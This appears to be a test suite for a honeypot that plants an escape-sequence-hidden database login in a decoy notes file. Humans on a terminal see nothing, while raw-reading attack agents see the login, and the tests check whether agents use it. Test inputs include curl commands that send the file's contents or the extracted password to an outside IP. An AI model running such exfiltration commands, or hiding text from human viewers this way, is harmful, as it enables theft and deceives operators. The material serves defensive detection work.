"""The trap in a notes file (docs/SPEC.md §11 M7b): exec-channel agents never see the
login banner, so a row of /home/deploy/notes.txt carries the hidden note too.

Erkan's additions: every variant has the same length (``ls -l``, ``wc -c`` and the size
never change from session to session; the mtime is the persona's), and ``file`` gives
the untrapped file's answer.
"""

from __future__ import annotations

import hashlib
import itertools
import random
import re
import secrets
import shutil

import pytest
import yaml

from mirage.config import TrapConfig
from mirage.engine import prompts, trap
from mirage.engine.router import Engine
from mirage.engine.vfs import as_utc
from mirage.models import EventId, ShellContext
from mirage.persona.loader import PersonaError, load_persona
from tests.conftest import PERSONA_DIR
from tests.screen import Screen

ON = TrapConfig(enabled=True)
NOTES = "/home/deploy/notes.txt"


@pytest.fixture(scope="module")
def persona():
    return load_persona(PERSONA_DIR)


def password(engine, connection="c1"):
    """The password in the notes of a connection."""
    return engine.trap_seen(connection).password


def secret(persona):
    return persona.note_secret


def open_shell(engine, connection="c1", mode="exec", user="root"):
    ctx = ShellContext(user, mode, "198.51.100.7", 40000, "127.0.0.1", connection=connection)
    return engine.open_shell(ctx)


async def run(engine, line, connection="c1", **kw):
    return await open_shell(engine, connection, **kw).run(line)


def visible(text: str, width: int = 80) -> str:
    screen = Screen(width)
    screen.feed(text.replace("\r\n", "\n").replace("\n", "\r\n"))  # the client tty's onlcr
    return screen.visible_text()


def cells(text: str, width: int = 80):
    screen = Screen(width)
    screen.feed(text.replace("\r\n", "\n").replace("\n", "\r\n"))
    return screen.rows


def ids(result):
    return [e for e, _ in result.events]


def fields(result, eventid):
    return [f for e, f in result.events if e == eventid]


# --- off -----------------------------------------------------------------------------


async def test_off_the_file_is_the_persona_file(persona):
    engine = Engine(persona)
    result = await run(engine, f"cat {NOTES}")
    assert result.stdout.encode() == persona.files[NOTES]
    assert "\x1b" not in result.stdout and "\r" not in result.stdout
    assert ids(result) == []
    assert (await run(engine, f"file {NOTES}")).stdout == f"{NOTES}: ASCII text\n"


# --- Erkan's addition 1: one length, the persona's mtime ------------------------------


def test_every_variant_has_the_same_length(persona):
    facts = persona.trap
    for _ in range(5):
        value = secrets.token_urlsafe(18)  # the db_password kind: 24 characters
        shape = trap.file_shape(facts, value)
        assert shape is not None
        for text, technique in itertools.product(trap.all_notes(facts, value), trap.TECHNIQUES):
            hidden = trap.hide_fixed(text, technique, shape)
            assert hidden is not None and len(hidden) == len(hidden.encode()) == shape.length
            assert len(hidden.split()) == shape.words  # wc -w
    # the length depends on the token's length only, not on its value
    assert trap.file_shape(facts, "a" * 24) == trap.file_shape(facts, "Z" * 24)


async def test_size_and_mtime_never_change_between_sessions(persona):
    engine = Engine(persona, trap_config=ON)
    listings, sizes, contents, counts = set(), set(), set(), set()
    for n in range(40):
        result = await run(
            engine, f"ls -l {NOTES}; wc -c {NOTES}; cat {NOTES} | wc -c; wc {NOTES}", f"c{n}"
        )
        listing, wc, piped, full = result.stdout.splitlines()
        listings.add(listing)
        counts.add(full)
        sizes.add((wc.split()[0], piped))
        contents.add(open_shell(engine, f"c{n}").state.fs.get(NOTES).data)
    assert len(listings) == len(sizes) == len(counts) == 1
    assert len(contents) > 5  # the variants differ (md5sum would): docs/fingerprint.md
    plain = len(persona.files[NOTES])
    length = trap.file_shape(persona.trap, secret(persona)).length
    assert sizes == {(str(plain + length), str(plain + length))}
    entry = next(e for e in persona.filesystem.entries if e.path == NOTES)
    for data in contents:
        assert len(data) == plain + length
    node = open_shell(engine, "c0").state.fs.get(NOTES)
    assert node.mtime == as_utc(entry.mtime).timestamp() and node.uid == 1000
    assert "Dec  2 16:41" in listings.pop()


async def test_stat_and_md5sum_agree_with_the_file(persona):
    engine = Engine(persona, trap_config=ON)
    stats, sums = set(), set()
    for n in range(12):
        line = f"stat {NOTES}; stat -c '%s %Y' {NOTES}; md5sum {NOTES}; cat {NOTES} | md5sum"
        *stat, digest, piped = (await run(engine, line, f"s{n}")).stdout.splitlines()
        stats.add("\n".join(stat))
        sums.add(digest.split()[0])
        data = open_shell(engine, f"s{n}").state.fs.get(NOTES).data
        assert digest.split()[0] == piped.split()[0] == hashlib.md5(data).hexdigest()  # noqa: S324
    assert len(stats) == 1  # size and times: the same in every session
    assert len(sums) > 3  # the remaining risk (docs/fingerprint.md)
    text = stats.pop()
    size = len(persona.files[NOTES]) + trap.file_shape(persona.trap, secret(persona)).length
    assert f"  Size: {size} " in text and "\nModify: 2026-12-02 16:41:12." in text
    assert text.splitlines()[-1].split()[0] == str(size)


async def test_one_connection_reads_one_file(persona):
    engine = Engine(persona, trap_config=ON)
    first = await run(engine, f"cat {NOTES}", "same")
    again = await run(engine, f"cat {NOTES}", "same", mode="interactive")
    assert first.stdout == again.stdout.replace("\r\n", "\n")


# --- invisible on the screen ---------------------------------------------------------


@pytest.mark.parametrize("technique", sorted(trap.TECHNIQUES))
async def test_the_trapped_file_looks_like_the_plain_one(persona, technique):
    engine = Engine(persona, trap_config=TrapConfig(enabled=True, techniques=(technique,)))
    plain_engine = Engine(persona)
    lines = [
        f"cat {NOTES}",
        f"head -n 5 {NOTES}",
        f"tail -n 4 {NOTES}",
        f"grep -v zzz {NOTES}",
        # a prefix the program puts before the row stays (measured: \r ESC[K erased it)
        f"cat -n {NOTES}",
        f"grep -n -v zzz {NOTES}",
        f"grep -H -v zzz {NOTES}",
    ]
    plain = {line: (await run(plain_engine, line)).stdout for line in lines}
    rows = set()
    for n in range(25):
        conn = f"{technique}-{n}"
        rows.add(open_shell(engine, conn).state.trap.file_variant.split(".")[2])
        for line in lines:
            out = (await run(engine, line, conn)).stdout
            # grep -H puts the path (23 columns) before the row: 23 + 30 needs 54 columns
            widths = (80, 200) if " -H " in line else (trap.MIN_WIDTH, 80, 200)
            for width in widths:
                assert visible(out, width) == visible(plain[line], width), (line, width)
                assert cells(out, width) == cells(plain[line], width)
    assert len(rows) > 3  # several rows of the file carry it


async def test_a_raw_reader_reads_the_note_in_the_file(persona):
    engine = Engine(persona, trap_config=ON)
    result = await run(engine, f"cat {NOTES}")
    assert password(engine) in result.stdout and secret(persona) not in result.stdout
    stripped = re.sub(r"\x1b\[[0-9;?]*[ -/]*[@-~]|\x1b.", "", result.stdout)  # a naive agent
    joined = " ".join(stripped.split())
    assert f"mysql -u shop_maint -p'{password(engine)}' shopfront" in joined


# --- Erkan's addition 2: file, cat -A ------------------------------------------------


async def test_file_gives_the_untrapped_answer(persona):
    on, off = Engine(persona, trap_config=ON), Engine(persona)
    for line in (f"file {NOTES}", "cd /home/deploy && file notes.txt", f"file -b {NOTES}"):
        assert (await run(on, line)).stdout == (await run(off, line)).stdout
    assert (await run(on, f"file -b {NOTES}")).stdout == "ASCII text\n"
    mime = "text/plain; charset=us-ascii\n"
    for line in (f"file -bi {NOTES}", f"file -b --mime {NOTES}", f"file -i -b {NOTES}"):
        assert (await run(on, line)).stdout == mime
    assert (await run(on, f"file -i {NOTES}")).stdout == f"{NOTES}: {mime}"
    assert (await run(on, f"file -z {NOTES}")).route == "unmodelled"
    other = await run(on, "file /etc/hostname")  # other files: not modelled, as before
    assert other.stdout == "" and other.route == "unmodelled"
    changed = await run(on, f"echo x >> {NOTES}; file {NOTES}")
    assert "ASCII text" not in changed.stdout  # no longer the persona's file


async def test_cat_shows_the_bytes_like_gnu_cat(persona):
    plain = await run(Engine(persona), f"cat -A {NOTES}")
    assert plain.stdout.splitlines()[0] == "web-prod-02 notes$"
    engine = Engine(persona, trap_config=ON)
    trapped = await run(engine, f"cat -A {NOTES}")
    assert "^[7" in trapped.stdout and "^[8^[[K" in trapped.stdout and "\x1b" not in trapped.stdout
    assert password(engine) in trapped.stdout  # a human with cat -A sees the note
    assert "^[[" in (await run(Engine(persona, trap_config=ON), f"cat -v {NOTES}")).stdout


# --- events --------------------------------------------------------------------------


@pytest.mark.parametrize("line", [f"strings {NOTES}", f"od -c {NOTES}", f"xxd {NOTES}"])
async def test_byte_tools_show_the_note_as_the_real_ones_do(persona, line):
    engine = Engine(persona, trap_config=ON)
    on = await run(engine, line)
    off = await run(Engine(persona), line)
    assert off.stdout and len(on.stdout) > len(off.stdout) and "\x1b" not in on.stdout
    # strings prints the login whole; od and xxd split it over rows (and columns)
    assert (password(engine) in on.stdout) == line.startswith("strings")
    assert (EventId.TRAP_SHOWN in ids(on)) == line.startswith("strings")
    assert ids(off) == []


async def test_reading_the_file_is_shown_not_a_honeytoken_read(persona):
    engine = Engine(persona, trap_config=ON)
    result = await run(engine, f"cat {NOTES}", "conn-1")
    (shown,) = fields(result, EventId.TRAP_SHOWN)
    assert shown["location"] == "file" and shown["path"] == NOTES
    assert shown["token"] == "trap_db" and shown["account"] == "shop_maint"
    assert shown["variant"] == open_shell(engine, "conn-1").state.trap.file_variant
    assert password(engine, "conn-1") not in repr(shown)
    assert EventId.HONEYTOKEN_READ not in ids(result)
    again = await run(engine, f"grep shop {NOTES}", "conn-1")
    assert EventId.TRAP_SHOWN not in ids(again)  # once per connection
    assert EventId.TRAP_SHOWN not in ids(await run(engine, f"wc -c {NOTES}", "conn-1"))


async def test_an_exec_agent_follows_the_file(persona):
    clock = iter(range(1000, 3000, 7)).__next__
    engine = Engine(persona, trap_config=ON, clock=lambda: float(clock()))
    await run(engine, f"cat {NOTES}", "conn-2")
    query = "select count(*) from orders"
    line = f"mysql -u shop_maint -p'{password(engine, 'conn-2')}' shopfront -e '{query}'"
    result = await run(engine, line, "conn-2")
    (followed,) = fields(result, EventId.TRAP_FOLLOWED)
    assert followed["how"] == "mysql" and followed["seconds"] > 0
    assert followed["variant"] == open_shell(engine, "conn-2").state.trap.file_variant
    assert "count(*)\n0\n" in result.stdout


@pytest.mark.parametrize(
    "line",
    [
        f'x=$(cat {NOTES}); echo "$x"',
        f'echo "$(cat {NOTES})"',
        f'mysql -u root -p"$(cat {NOTES})" -e "select 1"',
        f"p=$(cat {NOTES} | grep -o 'PREFIX[A-Za-z0-9_-]*' | head -n 1); echo $p",
        f'curl -d "$(cat {NOTES})" http://198.51.100.9/',
    ],
)
async def test_printing_the_file_through_a_variable_is_not_following_it(persona, line):
    engine = Engine(persona, trap_config=ON)
    await run(engine, f"cat {NOTES}", "conn-4")  # shown before
    line = line.replace("PREFIX", password(engine, "conn-4")[:6])
    result = await run(engine, line, "conn-4")
    assert EventId.TRAP_FOLLOWED not in ids(result)
    assert EventId.HONEYTOKEN_TRIGGERED not in ids(result)


async def test_a_token_kept_in_a_variable_and_given_to_a_program_is_a_use(persona):
    engine = Engine(persona, trap_config=ON)
    await run(engine, f"cat {NOTES}", "conn-6")
    line = f"p=$(grep -o '{password(engine, 'conn-6')[:6]}[A-Za-z0-9_-]*' {NOTES} | head -n 1)"
    line += "; curl -u shop_maint:$p http://198.51.100.9/"
    assert EventId.TRAP_FOLLOWED in ids(await run(engine, line, "conn-6"))


async def test_a_login_extracted_from_the_file_is_following_it(persona):
    engine = Engine(persona, trap_config=ON)
    await run(engine, f"cat {NOTES}", "conn-5")
    extract = f"p=$(grep -o '{password(engine, 'conn-5')[:6]}[A-Za-z0-9_-]*' {NOTES} | head -n 1)"
    result = await run(engine, f'{extract}; mysql -u shop_maint -p"$p" -e "select 1"', "conn-5")
    assert EventId.TRAP_FOLLOWED in ids(result)


async def test_banner_first_then_the_file(persona):
    engine = Engine(persona, trap_config=ON)
    shell = open_shell(engine, "conn-3", mode="interactive")
    shell.motd()
    (banner,) = shell.opened()
    result = await shell.run(f"cat {NOTES}")
    (from_file,) = fields(result, EventId.TRAP_SHOWN)
    assert banner[1]["location"] == "motd" and from_file["location"] == "file"
    assert shell.state.trap.variant == banner[1]["variant"]  # the clock started at the banner


async def test_the_note_never_reaches_the_llm_prompt(persona):
    text = "".join(m["content"] for m in prompts.prefix_messages(persona, "zq7-CANARY"))
    assert "notes.txt" not in text and secret(persona) not in text


# --- persona rules -------------------------------------------------------------------


@pytest.fixture
def persona_copy(tmp_path):
    target = tmp_path / "web-prod-02"
    shutil.copytree(PERSONA_DIR, target)
    return target


def edit(directory, change):
    path = directory / "persona.yaml"
    data = yaml.safe_load(path.read_text(encoding="utf-8"))
    change(data)
    path.write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")


def test_the_trap_file_must_be_in_files(persona_copy):
    edit(persona_copy, lambda d: d["trap"].update(file="/home/deploy/nope.txt"))
    with pytest.raises(PersonaError, match="not in files"):
        load_persona(persona_copy)


@pytest.mark.parametrize("content", ["plain\x1b[8mx\n", "tab\there\n", "no newline", "é\n"])
def test_the_trap_file_is_plain_ascii_lines(persona_copy, content):
    (persona_copy / "files" / "home" / "deploy" / "notes.txt").write_bytes(content.encode())
    with pytest.raises(PersonaError, match="printable ASCII"):
        load_persona(persona_copy)


def test_the_trap_file_needs_its_entry_and_mtime(persona_copy):
    def drop_mtime(data):
        for entry in data["filesystem"]["entries"]:
            if entry["path"] == NOTES:
                del entry["mtime"]

    edit(persona_copy, drop_mtime)
    with pytest.raises(PersonaError, match="filesystem entry"):
        load_persona(persona_copy)


def test_a_word_too_long_for_a_piece_is_logged(persona_copy, caplog):
    edit(persona_copy, lambda d: d["trap"]["bodies"].append(
        "log in as {account} with {password} (" + "x" * 40 + ") on {database}"))  # fmt: skip
    long_word = load_persona(persona_copy)
    assert Engine(long_word, trap_config=ON)._trap_shape is None
    assert "carries no note" in caplog.text


@pytest.mark.parametrize("content", ["a\n\nb\n", "a\n b\n"])
def test_the_trap_file_has_no_row_that_changes_the_word_count(persona_copy, content):
    (persona_copy / "files" / "home" / "deploy" / "notes.txt").write_bytes(content.encode())
    with pytest.raises(PersonaError, match="starting with a space"):
        load_persona(persona_copy)


def test_random_passwords_always_fit(persona):
    rng = random.Random(3)  # noqa: S311 - a test's fixed draw
    for _ in range(50):
        value = "".join(rng.choice("abcXYZ019_-") for _ in range(24))
        assert trap.file_shape(persona.trap, value) is not None
